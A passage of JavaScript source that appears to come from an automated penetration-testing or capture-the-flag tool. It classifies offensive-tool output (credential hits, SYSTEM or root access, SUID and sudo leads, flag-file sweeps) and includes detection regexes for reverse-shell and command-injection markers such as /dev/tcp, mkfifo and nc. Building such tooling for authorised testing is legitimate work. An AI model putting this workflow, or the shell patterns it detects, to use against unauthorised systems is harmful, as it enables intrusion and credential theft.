/*!
 * OBOL outcome contract. An observation and an operation's completion are different claims.
 * This module classifies supported output families without minting or retracting facts.
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};
  function esc(value) { return String(value == null ? '' : value).replace(/[&<>"']/g, function (c) { return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]; }); }
  function unique(values) { return values.filter(function (v, i) { return values.indexOf(v) === i; }); }
  function supported(f) { return f && (!f.state || f.state === 'supported'); }
  function snapshot(context) {
    context = context || {};
    if (OBOL.context && OBOL.context.snapshot) return OBOL.context.snapshot(context);
    return { target: context.target || '', targetDomain: context.targetDomain || '', authRealm: context.authRealm || '',
      principal: context.principal || '', credentialId: context.credentialId || '', service: context.service || '',
      locus: context.locus || '', attemptKey: context.attemptKey || '' };
  }
  function factProof(f) {
    return supported(f) && !/^(?:blocker\.|credential\.(?:validation|authorization)$|ssh\.key_rejected$)/.test(f.kind || '');
  }
  function observedMessages(facts, auth) {
    var ranked = facts.slice().sort(function (a, b) {
      function rank(f) { return /^(?:access\.|foothold\.|objective\.)/.test(f.kind) ? 0 : /\.authenticated$|credential\.validated/.test(f.kind) ? 1 : /^credential\.|^hash\./.test(f.kind) ? 2 : /^(ad\.|loot\.)/.test(f.kind) ? 3 : 4; }
      return rank(a) - rank(b);
    });
    var seen = {}, messages = [];
    ranked.forEach(function (f) {
      if (seen[f.kind]) return; seen[f.kind] = true;
      var v = f.value || {}, user = v.principal || v.user || v.username || '', message = '';
      if (/\.authenticated$/.test(f.kind)) message = f.kind.split('.')[0].toUpperCase() + ' authentication observed' + (user ? ' for ' + user : '') + '.';
      else if (f.kind === 'credential.validated') { if (!facts.some(function (p) { return /\.authenticated$/.test(p.kind); })) message = 'Authentication observed in the recorded context.'; }
      else if (/^credential\.(available|plaintext)$/.test(f.kind)) { if (!auth) message = 'Credential material recovered' + (user ? ' for ' + user : '') + '; recovery alone does not establish authentication.'; }
      else if (/^hash\./.test(f.kind)) message = 'Offline hash material recovered' + (user ? ' for ' + user : '') + '.';
      else if (f.kind === 'access.admin') message = 'Administrative capability demonstrated by the recorded output.';
      else if (f.kind === 'access.system' || f.kind === 'access.root') message = (f.kind === 'access.root' ? 'Root' : 'SYSTEM') + ' execution demonstrated.';
      else if (f.kind === 'host.rdp_enabled') message = 'RDP enabled on target (port 3389 unlocked for xfreerdp).';
      else if (f.kind === 'host.winrm_enabled') message = 'WinRM access enabled on target (port 5985 unlocked for evil-winrm).';
      else if (/^foothold\.|^access\.shell$/.test(f.kind)) message = 'A shell or execution foothold was observed in the recorded context.';
      else if (f.kind === 'ad.user_list') message = 'Directory accounts enumerated' + (v.count ? ': ' + v.count : '') + '.';
      else if (f.kind === 'privesc.sudo_binary') message = 'Sudo binary permitted: ' + (v.bin || v.binary || 'check GTFOBins') + '.';
      else if (f.kind === 'privesc.suid_candidate') message = 'Non-standard SUID binary found: ' + ((v.paths || []).join(', ') || v.bin || 'check GTFOBins') + '.';
      else if (f.kind === 'smb.readable_share') message = 'Readable SMB share confirmed' + ((v.share || v.name) ? ': ' + (v.share || v.name) : '') + '.';
      else if (f.kind === 'smb.guest_session') message = 'Unauthenticated SMB guest session accepted' + (user ? ' (user: ' + user + ')' : '') + '.';
      else {
        var label = OBOL.pack && OBOL.pack.friendly ? OBOL.pack.friendly(f.kind) : f.kind.replace(/[._]/g, ' ');
        message = 'Observed: ' + String(label || f.kind) + '.';
      }
      if (message && messages.indexOf(message) < 0) messages.push(message);
    });
    return messages.slice(0, 4);
  }
  function alreadyKnown(facts, previous) {
    var proof = facts.filter(factProof), prior = (previous && previous.facts) || previous || [];
    return proof.length > 0 && proof.every(function (f) {
      return prior.some(function (p) { return supported(p) && p.kind === f.kind && p.scope === f.scope
        && (OBOL.facts && OBOL.facts.valuesEqual ? OBOL.facts.valuesEqual(p.value, f.value) : JSON.stringify(p.value) === JSON.stringify(f.value)); });
    });
  }
  function observations(text) {
    var result = [];
    String(text || '').split(/\r?\n/).forEach(function (line) {
      var m = /^\s*(SMB|LDAPS?|WINRM(?:-SSL)?|SSH|MSSQL|RDP|FTP|WMI)\s+(\d{1,3}(?:\.\d{1,3}){3})\s+\d+\s+\S+\s+\[([+-])\]\s+(.*)$/i.exec(line);
      if (!m) return;
      if (/^(?:Executed command|Dumping|Enumerated|Spidering|Brute forcing|Copied|Deleted|Created)/i.test(m[4])) return;
      var principal = /^([^\s:]+)(?::|\s)/.exec(m[4]);
      var isAnchoredRejectPair = m[3] === '-'
        && /^(?:[^\\\s:]+\\)?[^\s:]+:\S+/.test(m[4])
        && !/\[REMOVED\]|Failed to (?:enumerate|create|connect)|Unknown SSH Version|\(User valid but cannot connect\)|STATUS_ACCESS_DENIED|access (?:is )?denied|insufficientAccessRights|\bINSUFF_ACCESS_RIGHTS\b|insufficient (?:access )?rights|Connection (?:refused|reset)|timed?\s*out|Could not (?:connect|resolve)|Name or service not known|STATUS_PASSWORD_(?:MUST_CHANGE|EXPIRED)|STATUS_ACCOUNT_(?:LOCKED_OUT|DISABLED|RESTRICTION|EXPIRED)|KRB_AP_ERR_SKEW/i.test(m[4]);
      var rawSvc = m[1].toLowerCase();
      if (rawSvc === 'winrm-ssl') rawSvc = 'winrm';
      else if (rawSvc === 'ldaps') rawSvc = 'ldap';
      result.push({ target: m[2], service: rawSvc, principal: principal ? principal[1] : '',
        authentication: m[3] === '+' ? 'accepted' : (/STATUS_LOGON_FAILURE|authentication failed|invalid (?:password|credentials)|KDC_ERR_CLIENT_REVOKED/i.test(m[4]) || isAnchoredRejectPair) ? 'rejected' : 'unresolved',
        authorization: /STATUS_ACCESS_DENIED|access (?:is )?denied|insufficientAccessRights|\bINSUFF_ACCESS_RIGHTS\b|insufficient (?:access )?rights|\(User valid but cannot connect\)/i.test(m[4]) ? 'denied' : 'unresolved' });
    });
    return result;
  }
  var _PROMPT_ONLY_LINE_RE = /^\s*(?:[┌╭]──.*|[└╰]─\s*[#$%>].*|\[\d{4}-\d{2}-\d{2}[ T]\d{2}:\d{2}:\d{2}[^\]]*\](?:\s*\[[^\]]+\])?|(?:\([^)]+\)\s*)?\[?[\w.\-]+@[\w.\-]+(?::[^\s#$%\]]*|\s+[^\r\n#$%\]]*)\]?\s*[#$%](?:\s+.*)?|(?:\*?Evil-WinRM\*?\s+)?PS\s+[A-Za-z]:[^>]*>(?:\s+.*)?|[A-Za-z]:\\[^>]*>(?:\s+.*)?)$/;
  var _NEG_EXPLOIT_RE = /^\s*\[-\]\s*(?:Did not find (?:an?\s+)?accessible named pipe|Exploit failed|Failed to (?:exploit|trigger|connect))\b|\bExploit completed,\s*but no session was created\b/im;
  function _isValidCurlJsonSuccess(rawCmd, body) {
    if (!/\bcurl\b/i.test(rawCmd || '') || !body || body.length < 2 || body.length > 262144) return false;
    var statusRe = /^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+(\d{3})\b/gim, sm, lastCode = 0;
    while ((sm = statusRe.exec(body)) !== null) lastCode = parseInt(sm[1], 10);
    if (lastCode >= 400) return false;
    var candidate = body.trim();
    if (lastCode > 0 && !(candidate.charAt(0) === '{' || candidate.charAt(0) === '[')) {
      var blankIdx = body.lastIndexOf('\n\n');
      var crlfIdx = body.lastIndexOf('\r\n\r\n');
      var splitAt = crlfIdx >= 0 ? crlfIdx + 4 : (blankIdx >= 0 ? blankIdx + 2 : -1);
      if (splitAt > 0) candidate = body.slice(splitAt).trim();
    }
    var firstCh = candidate.charAt(0), lastCh = candidate.charAt(candidate.length - 1);
    if (!((firstCh === '{' && lastCh === '}') || (firstCh === '[' && lastCh === ']'))) return false;
    try {
      var parsed = JSON.parse(candidate);
      if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
        var st = parseInt(parsed.status || parsed.statusCode || parsed.code, 10);
        if (st >= 400 && st < 600 && (parsed.error || parsed.message) && Object.keys(parsed).length <= 4) return false;
        if ((typeof parsed.error === 'string' && parsed.error.trim()) || (typeof parsed.error_msg === 'string' && parsed.error_msg.trim())) return false;
      }
      return true;
    } catch (e) {
      return false;
    }
  }
  function _isGnuWgetSuccess(body) {
    if (!body || /\bwget:\s*(?:server returned error|can't connect|bad address|download timed out|unable to resolve)/i.test(body)) return false;
    if (/\bFINISHED\s+--\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}--[\s\S]{0,320}?\bDownloaded:\s*[1-9]\d*\s+files?,/i.test(body)) return true;
    if (/\bHTTP request sent,\s*awaiting response\.\.\.\s*20\d\b/i.test(body)
        && /\b\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}\s+\([^)\r\n]+\)\s+-\s+[\x27\x60\u2018][^\x27\x60\u2019\r\n]+[\x27\u2019]\s+saved\s+\[\d+/i.test(body)) return true;
    return false;
  }
  function _isNpmInstallSuccess(rawCmd, body) {
    if (!/\bnpm\s+(?:install|i|ci)\b/i.test(rawCmd || '') || !body || /^\s*npm\s+ERR!/im.test(body)) return false;
    return /(?:^|\n)\s*(?:[\x60\u2514\u251c][\u2500-][\u252c\u2500-]|\+--|`--)\s+\S+@\d+\.\d+/m.test(body)
      || /\badded\s+\d+\s+packages?\b/i.test(body)
      || /\bup to date in\s+\d/i.test(body);
  }
  function _isDavtestComplete(rawCmd, body) {
    if (!body) return false;
    var isDav = /\bdavtest\b/i.test(rawCmd || '') || (/\bTesting DAV connection\b/i.test(body) && /\bSending test files\b/i.test(body));
    return isDav && (/^\s*PUT\s+\S+\s+(?:FAIL|SUCCEED)\b/im.test(body) || /\bSummary:/i.test(body));
  }
  function _isDavtestAllFail(rawCmd, body) {
    return _isDavtestComplete(rawCmd, body)
      && /^\s*PUT\s+\S+\s+FAIL\b/im.test(body)
      && !/^\s*(?:PUT|EXEC|MOVE|COPY)\s+\S+\s+SUCCEED\b/im.test(body);
  }
  function _isAgentConnectMissing(text, command, context) {
    var body = String(text || ''), rawCmd = String(command || '');
    var actId = (context && (context.actionId || context.action_id)) || '';
    var isLigoloMove = actId === 'pivot-ligolo' || actId === 'ligolo-tunnel-pivot';
    var isAgentCheckCmd = /\bagent(?:\.exe)?\b[^\r\n]*-connect\b/i.test(rawCmd)
      || /\btasklist\b[^\r\n]*\bagent\.exe\b/i.test(rawCmd)
      || /\bGet-Process\s+agent\b/i.test(rawCmd);
    if (!isAgentCheckCmd && !isLigoloMove) return false;
    var hasNoTaskMsg = /\bINFO:\s*No tasks are running(?:\s+which match the specified criteria\.?)?/i.test(body)
      || /\bCannot find a process with the name\s+["']?agent["']?/i.test(body);
    if (!hasNoTaskMsg) return false;
    var hasLiveAgentProof = /\bagent\.exe\s+\d+\b/i.test(body)
      || /\bAgent joined\b/i.test(body)
      || /\bHandles\s+NPM\(K\)\s+PM\(K\)\s+WS\(K\)[\s\S]{0,400}?\bagent\b/i.test(body);
    return !hasLiveAgentProof;
  }
  var _ACL_HIGHPRIV_PRIN_RE = /^(?:NT AUTHORITY\\SYSTEM|LocalSystem|SYSTEM|BUILTIN\\Administrators|Administrators|NT SERVICE\\TrustedInstaller|TrustedInstaller|CREATOR OWNER|APPLICATION PACKAGE AUTHORITY\\.*|ALL APPLICATION PACKAGES|ALL RESTRICTED APPLICATION PACKAGES|S-1-5-18|S-1-5-32-544|[^\\]+\\(?:Domain Admins|Enterprise Admins|Administrator))$/i;
  var _ACL_WRITE_BITS_RE = /\b(?:F|M|W|WA|WD|AD|GW|GA|WO|DC|DE|SD|WDAC|FULL|FULLCONTROL|MODIFY|WRITEDATA|CREATEFILES|APPENDDATA|WRITEKEY|SETVALUE|CREATESUBKEY|GENERICALL|GENERICWRITE|WRITE|WRITEDACL|CHANGEPERMISSIONS|WRITEOWNER|TAKEOWNERSHIP|ALLACCESS|FILE_ALL_ACCESS|FILE_ADD_FILE|FILE_WRITE_DATA|FILE_APPEND_DATA)\b/i;
  function _hasOnlyReadOnlyAcl(cmd, body) {
    var b = String(body || '');
    if (!b.trim() || /\b(?:Access is denied|UnauthorizedAccessException|PermissionDenied)\b/i.test(b)) return false;
    var hasAclCue = /\b(?:icacls|cacls|get-acl)\b/i.test(cmd)
      || /(?:NT AUTHORITY\\SYSTEM|BUILTIN\\Administrators|BUILTIN\\Users|Everyone|Authenticated Users):(?:\([A-Za-z,]+\))+|FileSystemRights\s*:|AccessControlType\s*:/i.test(b);
    if (!hasAclCue) return false;
    if (/Successfully processed 0 files/i.test(b)) return false;
    var clauseRe = /((?:NT AUTHORITY|BUILTIN|NT SERVICE|APPLICATION PACKAGE AUTHORITY|[A-Za-z0-9_.-]+)\\[A-Za-z0-9_. $-]{2,64}|\b(?:LocalSystem|SYSTEM|Administrators|TrustedInstaller|CREATOR OWNER|ALL (?:RESTRICTED )?APPLICATION PACKAGES|Everyone|Authenticated Users|INTERACTIVE|Users|S-1-5-\d+(?:-\d+)*)\b)[ \t]*(?:\[([^\]]+)\]|:(?:\([A-Za-z,]+\))+|:[ \t]*([^\s,;]+)|\s+Allow\s+([^\r\n]+))/gi;
    var m, sawAce = false;
    while ((m = clauseRe.exec(b)) !== null) {
      sawAce = true;
      var prin = m[1].trim();
      var rPart = m[2] || m[3] || m[4] || m[0].slice(m[1].length);
      if (!_ACL_HIGHPRIV_PRIN_RE.test(prin) && _ACL_WRITE_BITS_RE.test(rPart)) return false;
    }
    if (/FileSystemRights\s*:/i.test(b) && /IdentityReference\s*:/i.test(b)) {
      var flBlocks = b.split(/\r?\n\s*\r?\n/);
      for (var fi = 0; fi < flBlocks.length; fi++) {
        var blk = flBlocks[fi];
        if (!/AccessControlType\s*:\s*Allow/i.test(blk)) continue;
        var fsrM = /(?:FileSystemRights|RegistryRights)\s*:\s*([^\r\n]+)/i.exec(blk);
        var idrM = /IdentityReference\s*:\s*([^\r\n]+)/i.exec(blk);
        if (fsrM && idrM) {
          sawAce = true;
          if (!_ACL_HIGHPRIV_PRIN_RE.test(idrM[1].trim()) && _ACL_WRITE_BITS_RE.test(fsrM[1])) return false;
        }
      }
    }
    return sawAce;
  }
  function completion(text, command, opts) {
    var rawCmd = String(command || ''), cmd = rawCmd.toLowerCase(), body = String(text || '');
    var isStdoutRedirect = /(?:^|[\s;|&])(?:1?|&)>>?\s*(?!&)\S+/.test(rawCmd)
      || (/\bcurl\b/i.test(rawCmd) && /(?:^|\s)-(?:o|-output|O)\b/.test(rawCmd));
    var isSuidChmodCmd = /\bchmod\s+(?:-[a-zA-Z]+\s+)*(?:[ugoa]*\+s|[0-7]?[46]7[57][57])\b/i.test(rawCmd);
    if (/^\s*\[OBOL:\s*completed with no output\s*\/\s*nothing found\]\s*$/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (cmd && !body.trim() && isStdoutRedirect) {
      return { complete: false, negative: false };
    }
    var isReadOnlyEmptyNegCmd = /(?:^\s*|[;|&]\s*)(?:(?:sudo(?:\s+-u\s+\S+)?|timeout\s+\S+|env)\s+)*(?:curl|find|grep|egrep|fgrep|rg|getcap|which|whereis)\b/.test(cmd)
      || (/\bffuf\b/i.test(rawCmd) && !/Host:\s*[^\r\n]*FUZZ/i.test(rawCmd))
      || /\b(?:get-childitem|gci)\b.*(?:-include|-filter)\b/i.test(rawCmd)
      || /\bfor\s+\/f\b.*\bdir\s+\/b\b/i.test(rawCmd)
      || /\bdir\s+\/b\s+\/s\b/i.test(rawCmd);
    var bodyNoSectionHdrs = body.replace(/^\s*(?:---+|===+)\s*[A-Za-z0-9 _/.-]*\s*(?:---+|===+)\s*$/gim, '');
    if (cmd && !bodyNoSectionHdrs.trim() && !isStdoutRedirect && !isSuidChmodCmd && isReadOnlyEmptyNegCmd) {
      var hasPromptTracking = !!(opts && ('promptLine' in opts || 'followPrompt' in opts || (opts.context && ('promptLine' in opts.context || 'followPrompt' in opts.context))));
      var promptLineVal = String((opts && opts.promptLine) || (opts && opts.context && opts.context.promptLine) || '');
      var followPromptVal = String((opts && opts.followPrompt) || (opts && opts.context && opts.context.followPrompt) || '');
      var promptConfirmed = !hasPromptTracking || Boolean(promptLineVal.trim() || followPromptVal.trim());
      var isMutatingCurl = /(?:^\s*|[;|&]\s*)(?:(?:sudo(?:\s+-u\s+\S+)?|timeout\s+\S+|env)\s+)*curl\b/.test(cmd)
        && (/(?:\/dev\/tcp\/|\bmkfifo\b|\bbash(?:\s+|%20|\+)-[ic]\b|\bnc(?:at)?(?:\s+|%20|\+)|\bos\.system\b|\bsubprocess\b|\bexec\s*\(|\bsystem\s*\(|\binto\s+(?:outfile|dumpfile)\b|--data(?:-urlencode|-binary|-raw)?\b|-X\s+(?:POST|PUT|DELETE|PATCH)\b|`[^`\r\n]+`|%60|\$\([^)\r\n]*\)|%24%28|\$(?:IFS|\{IFS\})|%24(?:%7b)?IFS|(?:\/|%2f)(?:usr(?:\/|%2f))?s?bin(?:\/|%2f)(?:ba|da|z|k|a)?sh\b|(?:\||;|%7c|%3b)\s*(?:sudo(?:\s+|%20|\+))?(?:ba|da|z|k|a)?sh\b)/i.test(rawCmd)
          || /(?:^|\s)-(?:d|F)\s/.test(rawCmd));
      var isMutatingFind = /(?:^\s*|[;|&]\s*)(?:(?:sudo(?:\s+-u\s+\S+)?|timeout\s+\S+|env)\s+)*find\b/.test(cmd)
        && /(?:^|\s)-(?:exec|execdir|ok|okdir|delete)\b/i.test(rawCmd);
      if (promptConfirmed && !isMutatingCurl && !isMutatingFind) {
        return { complete: true, negative: true };
      }
    }
    if (/===\s*OBOL_SYSTEM_SWEEP_COMPLETE\s*===/i.test(body)) {
      return { complete: true, negative: !/\b[0-9a-f]{32}\b/i.test(body) };
    }
    var isOnHostFlagSweepCmd = (/\bfor\s+\/[df]\b.*\bdir\b/i.test(rawCmd) || /\b(?:get-childitem|gci)\b.*(?:-include|-filter)\b/i.test(rawCmd) || /\bdir\s+\/b\s+\/s\b/i.test(rawCmd) || /(?:^|[\s;|&])find\s+\/\b/i.test(rawCmd))
      && /(?:local|user|proof|root)\.txt|\*local\*|\*user\*|\*proof\*|\*root\*/i.test(rawCmd);
    var isUnprivRootFlagSweep = ((opts && opts.actionId === 'flag-hunt-root-linux')
        || (/(?:^|[\s;|&])find\s+\/root\b/i.test(rawCmd) && /(?:proof|root)\.txt/i.test(rawCmd)))
      && /\buid=[1-9]\d*\(/.test(body)
      && !/\b(?:e?uid)=0\(/i.test(body)
      && !/^\s*root\s*$/im.test(body)
      && !/\b[0-9a-f]{32}\b/i.test(body)
      && !/[\\/](?:proof|root)\.txt\b[^\r\n]*\r?\n\s*[0-9a-f]{32}\b/i.test(body);
    if (isOnHostFlagSweepCmd && !isUnprivRootFlagSweep && body.trim() && !/\b[0-9a-f]{32}\b/i.test(body) && !/[\\/](?:local|user|proof|root|flag)\.txt\b/i.test(body)
        && !/\b(?:ParserError|AmpersandNotAllowed|is not recognized as an internal or external command|command not found|SyntaxError)\b/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (/\bSaved corefile\s+\S+/i.test(body)) {
      return { complete: true, negative: false };
    }
    if (/100%\s*\|[*=]+\|/.test(body) && !/\bwget:\s*(?:server returned error|can't connect|bad address|download timed out)/i.test(body)) {
      return { complete: true, negative: false };
    }
    if (_isGnuWgetSuccess(body)) {
      return { complete: true, negative: false };
    }
    if (_isNpmInstallSuccess(rawCmd, body)) {
      return { complete: true, negative: false };
    }
    if (_isValidCurlJsonSuccess(rawCmd, body)) {
      return { complete: true, negative: false };
    }
    if (_isDavtestComplete(rawCmd, body)) {
      return { complete: true, negative: _isDavtestAllFail(rawCmd, body) };
    }
    if (/\bwfuzz\b/.test(cmd) || (/Total time:/i.test(body) && /Processed Requests:/i.test(body) && /Filtered Requests:/i.test(body))) {
      if (/\bFatal exception:/i.test(body)) return { complete: false, negative: false };
      var wfProcM = /Processed Requests:\s*(\d+)/i.exec(body);
      var wfFiltM = /Filtered Requests:\s*(\d+)/i.exec(body);
      if (wfProcM && wfFiltM) {
        var wfProc = parseInt(wfProcM[1], 10), wfFilt = parseInt(wfFiltM[1], 10);
        var hasWfHitRow = /^\s*\d{5,10}:\s+(?:C=)?\d{3}\b/m.test(body);
        var wfZero = ((wfProc === 0 || wfFilt >= wfProc) && !hasWfHitRow) || (/ID\s+Response\s+Lines/i.test(body) && !hasWfHitRow);
        return { complete: true, negative: wfZero };
      }
    }
    if (/\bEnding ike-scan\b[^\r\n]*:\s*\d+\s+hosts?\s+scanned\b/i.test(body)) {
      return { complete: true, negative: /\b0\s+returned\s+handshake;\s*0\s+returned\s+notify\b/i.test(body) };
    }
    if ((/\b(?:l?ftp(?:-ssl)?|ncftp)\b/i.test(rawCmd) || /^\s*ftp>\s*(?:ls|dir)\b/im.test(body) || (/^\s*(?:ls|dir)\b/i.test(rawCmd) && /^\s*(?:150|125)\s+/m.test(body)))
        && /^\s*(?:150|125)\s+[^\r\n]*\r?\n(?:\s*\r?\n)*\s*226[\s-]/m.test(body)) {
      return { complete: true, negative: true };
    }
    if (/\[CRITICAL\]\s*all tested parameters do not appear to be injectable/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (/\bsmtp-user-enum\b/.test(cmd) || /#{5,}\s*Scan\s+completed\s*#{5,}/i.test(body)) {
      var smtpDone = /\bScan\s+completed\b/i.test(body);
      var smtpZero = /\b0\s+results?\b/i.test(body) && !/^\s*\S+\s+exists\s*$/im.test(body);
      if (smtpDone) return { complete: true, negative: smtpZero };
    }
    if (/\[~\]\s*Custom\s+SUID\s+Binaries\b[\s\S]*?-{10,}/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (/\b1978\b/.test(cmd) && !body.trim()) {
      return { complete: true, negative: true };
    }
    if (/\[\+\]\s*Execution complete\b|CompletedProcess\(args=\[/i.test(body) && !/\b(?:uid=\d+\(|nt authority\\|Command shell session|Meterpreter session)\b/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (cmd && body.trim()) {
      var nonEmptyLines = body.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(Boolean);
      if (!isStdoutRedirect && !isSuidChmodCmd && nonEmptyLines.length >= 1 && nonEmptyLines.length <= 4 && nonEmptyLines.every(function (l) { return _PROMPT_ONLY_LINE_RE.test(l); })) {
        return { complete: true, negative: true };
      }
      if (/(?:^|[\s;|&])find\s+\S/.test(cmd) && !/\[truncated(?:[,\]]| output)|\[output truncated\]|output (?:was )?truncated/i.test(body)) {
        var findContentLines = nonEmptyLines.filter(function (l) { return !_PROMPT_ONLY_LINE_RE.test(l); });
        if (findContentLines.length >= 1 && findContentLines.every(function (l) { return /^\/[^\r\n]*$/.test(l) || /^find:\s+[^\r\n]*:\s+(?:Permission denied|No such file or directory)$/i.test(l); })) {
          return { complete: true, negative: true };
        }
      }
    }
    if (/\bnmap\b|\bmasscan\b/.test(cmd) || /<nmaprun\b|Nmap scan report for/.test(body)) {
      var nmapDone = /\bNmap done:\s*\d+ IP address(?:es)?\s*\(\d+ hosts? up\)\s*scanned|<finished\b[^>]*\bexit=["']success["']/i.test(body);
      var allTableNonOpen = nmapDone && /^[ \t]*\d{1,5}\/(?:tcp|udp)[ \t]+(?:closed|filtered)\b/im.test(body) && !/^[ \t]*\d{1,5}\/(?:tcp|udp)[ \t]+open\b/im.test(body) && !/^[ \t]*\|[_ ]/m.test(body);
      return { complete: nmapDone, negative: nmapDone && (/\bNmap done:\s*\d+ IP address(?:es)?\s*\(0 hosts? up\)|All \d+ scanned ports[^\r\n]*(?:closed|filtered|ignored states)/i.test(body) || allTableNonOpen) };
    }
    if (/\b(?:hashcat|john)\b/.test(cmd)) return { complete: /Status\.*:\s*(?:Exhausted|Cracked)|\d+ password hashes? cracked,\s*\d+ left|No password hashes (?:left to crack|loaded)|Session completed/i.test(body), negative: (/Status\.*:\s*Exhausted|\b0 password hashes? cracked,\s*\d+ left|No password hashes (?:left to crack|loaded)/i.test(body) && !/\b[1-9]\d* password hashes? cracked/i.test(body)) };
    if (/\bldapsearch\b/.test(cmd)) return { complete: /^result:\s*0\s+Success\s*$/im.test(body), negative: /^result:\s*0\s+Success\s*$/im.test(body) && /^#?\s*numEntries:\s*0\s*$/im.test(body) };
    if (/\b(?:impacket-[\w-]+|getnpusers|getuserspns|finddelegation|lookupsid|rpcdump)\b/.test(cmd)) {
      var impNone = /doesn't have UF_DONT_REQUIRE_PREAUTH set|\b(?:No entries found|Total of records returned\s+0|No SPNs found|No delegation found)\b/i.test(body);
      var impErr = !impNone && /^\s*\[-\]\s*(?:list index out of range|rpc_s_access_denied|[^\r\n]*(?:Error|failed|timed out|refused|reset|unreachable|not\s+writable))\b/im.test(body);
      if (impErr) return { complete: false, negative: false };
      return { complete: impNone || /Impacket v\d|\[\*\]\s*Received\s+\d+\s+endpoints\./i.test(body), negative: impNone };
    }
    if (/\[-\]\s*No local su switch succeeded for tested candidates\./i.test(body) && !/^\s*SWITCH_OK\b/im.test(body)) {
      return { complete: true, negative: true };
    }
    if (/doesn't have UF_DONT_REQUIRE_PREAUTH set|\bNo entries found!|\b(?:is\s+not|isn't|are\s+not|aren't|was\s+not|wasn't|were\s+not|weren't)\s+(?:vulnerable|exploitable|affected)\b|\bthis instance is patched\b|\bmay not run sudo\b|\bnot allowed to run sudo\b|\bis not in the sudoers file\b|\bdoas:\s*Authentication failed\b|\bSTATUS_PRIVILEGE_NOT_HELD\b|\b0xC0000061\b|\bPrivilege not held\b|\[\+\]\s*0 passwords? have been found\b|\b(?:ciphertext length (?:was|is) not divisible by|bad decrypt|wrong final block length|padding (?:error|is invalid)|decryption failed|unable to decrypt)\b/i.test(body)
        || ((/\bsudo\s+-n\b/i.test(cmd) || /^\s*(?:linux-enum|linpeas)\b/i.test(cmd)) && /\bsudo:\s*a password is required\b/i.test(body))) {
      return { complete: true, negative: true };
    }
    if ((/\baccesschk(?:64)?(?:\.exe)?\b/i.test(cmd) && /\bError:\s*No matching objects found\.?/i.test(body))
        || /^\s*(?:\[[^\]]+\]\s*)?Error:\s*No matching objects found\.?\s*$/im.test(body)) {
      return { complete: true, negative: true };
    }
    if (/\bERROR:\s*The system was unable to find the specified registry key or value\.?/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (/Currently stored credentials:/i.test(body)
        && (/\*\s*(?:NONE|NINGUNO|KEINE|AUCUN)\s*\*/i.test(body)
          || !/^\s*Target:\s*(?!(?:LegacyGeneric:target=(?:XboxLive|WindowsLive|SSO_POP|OneDrive|MicrosoftOffice)|MicrosoftAccount:target=|WindowsLive:(?:target=)?virtualapp\/didlogical))\S+/im.test(body))
        && !/\bSaved\s+[A-Z0-9_.-]+\s+credentials\b/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (_hasOnlyReadOnlyAcl(cmd, body)) {
      return { complete: true, negative: true };
    }
    if (!/^\s*total\s+\d+/im.test(body) && !/\b(?:Permission denied|No such file or directory)\b/i.test(body)) {
      var singleLsRows = body.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(function (l) {
        return /^[-dlcbps][rwxstST-]{9}[.+@]?\s+\d+\s+\S+\s+\S+/.test(l);
      });
      if (singleLsRows.length === 1
          && /^-[rwx-]{2}[^sSwW][rwx-]{2}[^sSwW]r-[x-]\s+\d+\s+root\s+root\b/.test(singleLsRows[0])
          && !/(?:local|user|proof|root)\.txt|\bflag\b|id_(?:rsa|dsa|ecdsa|ed25519)|\.(?:kdbx|pfx|pem|key|p12|zip|7z|rar|sqlite3?|db|bak|conf|ini|env|xml|ps1)$|(?:passwd|shadow|sudoers|credentials|secret|password)/i.test(singleLsRows[0])) {
        return { complete: true, negative: true };
      }
    }
    if ((/\bldd\b/i.test(cmd) || /(?:linux-vdso\.so|=>\s+\/(?:usr\/)?lib)/i.test(body))
        && /(?:linux-vdso\.so|ld-linux[^\s]*\.so|=>\s+\/(?:usr\/)?lib)/i.test(body)
        && !/\b(?:not found|Permission denied|not a dynamic executable|No such file or directory)\b/i.test(body)
        && !/=>\s+\/(?:opt|home|tmp|var\/tmp|dev\/shm|srv|var\/backups|usr\/local)\//i.test(body)) {
      return { complete: true, negative: true };
    }
    if (_NEG_EXPLOIT_RE.test(body) && !/\b(?:Command shell|Meterpreter)\s+session\s+\d+\s+opened\b|\buid=\d+\([A-Za-z0-9_.-]+\)|\bnt authority\\(?:system|local service|network service)\b/i.test(body)) {
      return { complete: true, negative: true };
    }
    if (/\[OBOL-MYSQL\]/i.test(body)) {
      if (/\[OBOL-MYSQL\][^\r\n]*\bstatus=dumped\b/i.test(body) || /\bINSERT\s+INTO\b/i.test(body)) {
        return { complete: true, negative: false };
      }
      if (/\[OBOL-MYSQL\][^\r\n]*\bstatus=(?:empty_default_schemas|client_not_found|auth_denied)\b/i.test(body)) {
        return { complete: true, negative: true };
      }
    }
    if ((/\bEmpty set\s*\(\d+(?:\.\d+)?\s*sec\)|^\s*\(0 rows?\)\s*$|^\s*0 rows? in set\b/im.test(body)) && !/\b[1-9]\d*\s+rows?\s+in\s+set\b|^\s*\([1-9]\d*\s+rows?\)\s*$/im.test(body)) {
      return { complete: true, negative: true };
    }
    if ((/PRIVILEGES INFORMATION/i.test(body) && /Privilege Name|[-=]{5,}|\bSe[A-Z][A-Za-z]+Privilege\b/i.test(body)) || (/\bwhoami\s+\/priv\b/i.test(cmd) && /\bSe[A-Z][A-Za-z]+Privilege\b/.test(body))) {
      var hasWinPriv = /\b(?:SeImpersonatePrivilege|SeAssignPrimaryTokenPrivilege|SeBackupPrivilege|SeRestorePrivilege|SeDebugPrivilege|SeTakeOwnershipPrivilege|SeLoadDriverPrivilege|SeManageVolumePrivilege|SeCreateTokenPrivilege|SeTcbPrivilege|SeRelabelPrivilege)\b/i.test(body);
      return { complete: true, negative: !hasWinPriv };
    }
    if (/(?:^|[\s;|&])(?:dig|host|nslookup)\b/.test(cmd)) {
